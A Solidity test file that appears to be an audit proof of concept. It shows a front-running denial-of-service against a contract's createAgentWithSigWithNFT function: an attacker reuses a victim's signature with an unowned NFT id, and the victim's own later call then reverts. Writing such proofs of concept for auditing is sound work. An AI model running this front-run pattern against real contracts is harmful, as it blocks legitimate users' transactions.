// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_225_L01_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);
        _impact("cond_front_run", 1);

        MockERC721 nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));

        address victim = vm.addr(0xA11CE);
        nft.mint(victim, 1);
        nft.mint(victim, 2);

        string memory prop = "proposal";
        string memory url = "server";

        // Before probe: legitimate call with a different projectId and owned tokenId 2
        bytes32 pid2 = bytes32(uint256(1));
        (bytes memory sig2, ) = generateSignature(pid2, prop, url);
        bytes memory dataBefore = abi.encodeWithSignature(
            "createAgentWithSigWithNFT(bytes32,string,address,string,bytes,uint256)",
            pid2, prop, address(0), url, sig2, 2
        );
        vm.prank(victim);
        bool okBefore = _probe("victimCreateAgent", address(blueprint), dataBefore);
        assertTrue(okBefore, "before probe failed");

        // Attack: front-run with unowned tokenId 999
        (bytes memory sigTarget, ) = generateSignature(projectId, prop, url);
        address attacker = vm.addr(0xBEEF);
        bytes memory dataAttack = abi.encodeWithSignature(
            "createAgentWithSigWithNFT(bytes32,string,address,string,bytes,uint256)",
            projectId, prop, address(0), url, sigTarget, 999
        );
        vm.prank(attacker);
        (bool okAttack, ) = address(blueprint).call(dataAttack);
        assertFalse(okAttack, "attack should revert");

        // After probe: victim's original call with target projectId and owned tokenId 1
        bytes memory dataAfter = abi.encodeWithSignature(
            "createAgentWithSigWithNFT(bytes32,string,address,string,bytes,uint256)",
            projectId, prop, address(0), url, sigTarget, 1
        );
        vm.prank(victim);
        bool okAfter = _probe("victimCreateAgent", address(blueprint), dataAfter);
        assertFalse(okAfter, "DoS: victim call should revert");
    }
}
